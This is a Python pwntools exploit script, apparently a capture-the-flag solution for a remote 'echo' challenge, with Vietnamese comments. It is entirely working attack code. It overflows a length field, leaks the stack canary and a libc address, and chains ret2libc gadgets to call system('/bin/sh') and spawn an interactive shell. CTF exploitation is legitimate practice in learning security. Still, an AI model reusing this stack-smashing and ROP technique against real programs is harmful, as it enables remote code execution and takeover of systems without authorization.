from pwn import *

# Set context 64-bit để tránh lỗi ValueError: pack() của Pwntools
context.arch = 'amd64' 
context.log_level = 'info'

p = process('./echo')
p = remote('echo.challs.srdnlen.it', 1091) 

# =========================================================================
# BƯỚC 1: MỞ RỘNG ĐỘ DÀI LÊN 72 (0x48)
# =========================================================================
log.info("Step 1: Overwriting length to 72")
payload1 = b'A' * 64 + b'\x48'
p.sendafter(b"echo ", payload1)

# =========================================================================
# BƯỚC 2: LEAK CANARY & MỞ RỘNG ĐỘ DÀI LÊN 119 (0x77)
# =========================================================================
log.info("Step 2: Leaking Canary and setting length to 119")
payload2 = b'A' * 64 + b'\x77' + b'C' * 7 + b'B'
p.sendafter(b"echo ", payload2)

p.recvuntil(b'C' * 7 + b'B')
canary = u64(b'\x00' + p.recv(7))
log.success(f"Leaked Canary: {hex(canary)}")

# =========================================================================
# BƯỚC 3: LEAK LIBC TRỰC TIẾP TỪ STACK & MỞ RỘNG LÊN 255 (0xff)
# =========================================================================
log.info("Step 3: Leaking Libc (__libc_start_call_main) from Stack")
payload3  = b'A' * 64 + b'\xff' + b'C' * 7
payload3 += b'D' * 8 
payload3 += b'E' * 8 
payload3 += b'F' * 8 
payload3 += b'G' * 8 
payload3 += b'H' * 8 
payload3 += b'I' * 8 

p.sendafter(b"echo ", payload3)

p.recvuntil(b'I' * 8)
libc_leak = u64(p.recv(6).ljust(8, b'\x00'))
log.success(f"Leaked Libc: {hex(libc_leak)}")

# =========================================================================
# BƯỚC 4: TÍNH TOÁN CÁC ĐỊA CHỈ TRONG LIBC VÀ LẤY SHELL (AUTO)
# =========================================================================
log.info("Step 4: Auto-calculating ROP chain using local Libc")

# 1. Tính Libc Base 
libc_base = libc_leak - 0x2a1ca
log.success(f"Real Libc Base: {hex(libc_base)}")

# 2. Khai báo thư viện Libc 
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

# [FIX LỖI PWNTOOLS] Load ROP trước khi gán Base Address
rop_libc = ROP(libc)

# 3. Gắn base address vào để tính offset tự động
libc.address = libc_base 

# 4. Tìm gadget (cộng thêm base address thủ công nếu cần, nhưng do đã set libc.address nên chỉ cần lấy)
POP_RDI = libc.address + rop_libc.find_gadget(['pop rdi', 'ret'])[0]
RET     = libc.address + rop_libc.find_gadget(['ret'])[0]
SYSTEM  = libc.sym['system']
BIN_SH  = next(libc.search(b'/bin/sh'))

log.info(f"Found pop rdi: {hex(POP_RDI)}")
log.info(f"Found ret: {hex(RET)}")
log.info(f"Found system: {hex(SYSTEM)}")
log.info(f"Found /bin/sh: {hex(BIN_SH)}")

# 5. Lắp ráp Payload cuối cùng
payload4  = b'\x00' + b'A' * 71 
payload4 += p64(canary) 
payload4 += b'B' * 8 # Khôi phục Saved RBP
payload4 += p64(RET) + p64(POP_RDI) + p64(BIN_SH) + p64(SYSTEM)

p.sendlineafter(b"echo ", payload4)

log.success("=== ENJOY YOUR SHELL ===")
p.interactive()